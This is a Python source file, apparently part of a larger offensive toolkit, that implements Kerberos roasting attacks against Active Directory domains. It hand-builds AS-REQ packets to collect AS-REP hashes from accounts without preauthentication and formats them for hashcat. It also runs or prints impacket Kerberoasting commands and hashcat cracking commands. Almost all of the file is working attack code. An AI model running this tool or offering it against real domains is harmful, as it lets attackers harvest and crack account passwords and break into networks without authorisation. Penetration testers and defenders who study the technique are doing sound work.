#!/usr/bin/env python3
"""offensive-kerberos - Kerberos roast toolkit.

AS-REP roasting implemented in pure Python (DER + AS-REQ + AS-REP parse) and
emits hashcat 18200 lines. Kerberoasting runs through impacket when present,
otherwise prints the exact command. No domain controller is contacted beyond the
KDC port you name.
"""
import argparse
import hashlib
import os
import random
import shutil
import socket
import struct
import subprocess
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log


def derlen(n):
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def tlv(tag, payload):
    return bytes([tag]) + derlen(len(payload)) + payload


def der_int(n):
    if n == 0:
        payload = b"\x00"
    else:
        payload = n.to_bytes((n.bit_length() + 8) // 8, "big")
        if payload[0] & 0x80:
            payload = b"\x00" + payload
    return tlv(0x02, payload)


def der_str(s):
    return tlv(0x1B, s.encode())          # GeneralString


def der_seq(*items):
    return tlv(0x30, b"".join(items))


def der_ctx(num, payload, constructed=True):
    return tlv((0xA0 if constructed else 0x80) | num, payload)


def principal(name):
    parts = name.split("/")
    strings = der_seq(*[der_str(p) for p in parts])
    return der_seq(der_ctx(0, der_int(1), False), der_ctx(1, strings, True))


def kerberos_time(minutes_ahead=0):
    import time
    t = time.gmtime(time.time() + minutes_ahead * 60)
    return der_str(time.strftime("%Y%m%d%H%M%SZ", t))


def as_req(user, realm, kdc_host, etype=23, nonce=None):
    nonce = nonce or random.randint(1, 2 ** 31 - 1)
    opts = der_ctx(0, tlv(0x03, b"\x40\x00\x00\x00"), False)   # forwardable
    body = der_seq(
        opts,
        der_ctx(1, principal(user), True),
        der_ctx(2, der_str(realm.upper()), False),
        der_ctx(3, principal("krbtgt/" + realm.upper() + "@" + realm.upper()), True),
        der_ctx(5, kerberos_time(1), False),
        der_ctx(7, der_int(nonce), False),
        der_ctx(8, tlv(0x30, der_int(etype)), True),
    )
    kdc_req = der_seq(
        der_ctx(1, der_int(5), False),
        der_ctx(2, der_int(10), False),
        der_ctx(4, body, True),
    )
    return tlv(0x6A, kdc_req), nonce


def parse_tlv(data, off=0):
    tag = data[off]
    off += 1
    l = data[off]
    off += 1
    if l & 0x80:
        n = l & 0x7F
        length = int.from_bytes(data[off:off + n], "big")
        off += n
    else:
        length = l
    return tag, data[off:off + length], off + length


def list_tlv(data):
    out, off = [], 0
    while off < len(data):
        try:
            tag, val, nxt = parse_tlv(data, off)
        except Exception:
            break
        out.append((tag, val))
        off = nxt
    return out


def find_tag(data, wanted, depth=0):
    """Walk nested TLVs looking for the first tag byte `wanted`."""
    off = 0
    while off < len(data):
        try:
            tag, val, nxt = parse_tlv(data, off)
        except Exception:
            return None
        if tag == wanted:
            return val
        if tag & 0xA0 == 0xA0 or tag == 0x30:
            inner = find_tag(val, wanted, depth + 1)
            if inner is not None:
                return inner
        off = nxt
    return None


DER_MSG_TYPE = b"\x02\x01\x0b"


def kdc_send(host, port, pkt, timeout=5):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    s.sendto(pkt, (host, port))
    data, _ = s.recvfrom(4096)
    s.close()
    return data


def asrep_roast(user, realm, kdc_host, port, timeout, out):
    log.info(f"AS-REP roast {user}@{realm} via {kdc_host}:{port}")
    pkt, nonce = as_req(user, realm, kdc_host)
    try:
        resp = kdc_send(kdc_host, port, pkt, timeout)
    except Exception as e:
        log.err(f"KDC tidak menjawab: {e}")
        return None

    tag, body, _ = parse_tlv(resp)
    if tag == 0x7E:                       # KRB-ERROR
        code = find_tag(body, 0x03)
        name = find_tag(body, 0x0B)
        reason = int.from_bytes(code, "big") if code else 0
        text = name.decode("latin-1", "ignore") if name else "?"
        hint = {6: "principal unknown", 12: "policy rejects", 18: "preauth required "
                "(akun ini TIDAK rentan AS-REP)", 23: "ticket expired"}.get(reason, "")
        log.warn(f"KRB-ERROR {reason} {text} {hint}")
        return None

    if tag != 0x6B:                       # AS-REP
        log.err(f"tag tidak dikenal: 0x{tag:02x}")
        return None

    enc = None
    for tag, val in list_tlv(body):
        if tag == 0x30:
            enc = val                      # enc-part adalah SEQUENCE terakhir
    if enc is None:
        log.err("enc-part tidak ditemukan")
        return None
    # enc-part: SEQUENCE { etype INTEGER, cipher OCTET STRING }
    cipher = None
    for t, v in list_tlv(enc):
        if t == 0x04:
            cipher = v
    if not cipher:
        log.err("cipher tidak ditemukan di enc-part")
        return None

    etype = 23
    hexstr = cipher.hex()
    # hashcat 18200: $krb5asrep$<etype>$user@REALM:<checksum$edata>
    line = f"$krb5asrep${etype}${user}@{realm.upper()}:{hexstr[:32]}${hexstr[32:]}"
    log.ok(f"hash AS-REP {len(cipher)}b")
    print(line)
    if out:
        open(out, "a").write(line + "\n")
        log.ok(f"tersimpan -> {out}")
    log.info(f"crack: hashcat -m 18200 {out or 'hash.txt'} rockyou.txt")
    return line


def kerberoast(user, password, domain, dc, out):
    if not shutil.which("impacket-GetUserSPNs"):
        log.warn("impacket tidak terpasang")
        log.raw(f"    impacket-GetUserSPNs {domain}/{user}:{password} -dc-ip {dc} "
                f"-request -outputfile {out or 'kerb.txt'}")
        log.raw("    hashcat -m 13100 kerb.txt rockyou.txt")
        return None
    cmd = ["impacket-GetUserSPNs", f"{domain}/{user}:{password}", "-dc-ip", dc,
           "-request", "-outputfile", out or "kerb.txt"]
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=180)
        text = (r.stdout + r.stderr).decode("utf-8", "ignore")
        for line in text.splitlines():
            if line.startswith("$krb5tgs$"):
                log.ok(line[:80])
        log.info(f"output -> {out or 'kerb.txt'}")
        return text
    except Exception as e:
        log.err(str(e))
        return None


def run(a):
    log.banner("kerberos")
    if a.asrep:
        users = log.read_list(a.asrep)
        log.info(f"{len(users)} user, realm {a.realm}, kdc {a.dc}")
        hits = 0
        for u in users:
            line = asrep_roast(u.strip(), a.realm, a.dc, a.port, a.timeout, a.out)
            if line:
                hits += 1
        log.ok(f"{hits}/{len(users)} akun tanpa preauth")
        return 0 if hits else 1
    if a.kerberoast:
        kerberoast(a.user, a.password, a.realm, a.dc, a.out)
        return 0
    if a.der_dump:
        pkt, _ = as_req(a.user, a.realm or "CORP.LOCAL", a.dc)
        print(pkt.hex())
        return 0
    log.err("pakai --asrep users.txt --realm X --dc IP | --kerberoast")
    return 1


def add_args(p):
    p.add_argument("--asrep", default="", help="file daftar user")
    p.add_argument("--kerberoast", action="store_true")
    p.add_argument("--realm", default="CORP.LOCAL")
    p.add_argument("--dc", default="127.0.0.1")
    p.add_argument("--user", default="")
    p.add_argument("--password", default="")
    p.add_argument("--port", type=int, default=88)
    p.add_argument("--out", default="")
    p.add_argument("--timeout", type=float, default=5)
    p.add_argument("--der-dump", action="store_true", help="cetak AS-REQ hex untuk debug")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_kerberos", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
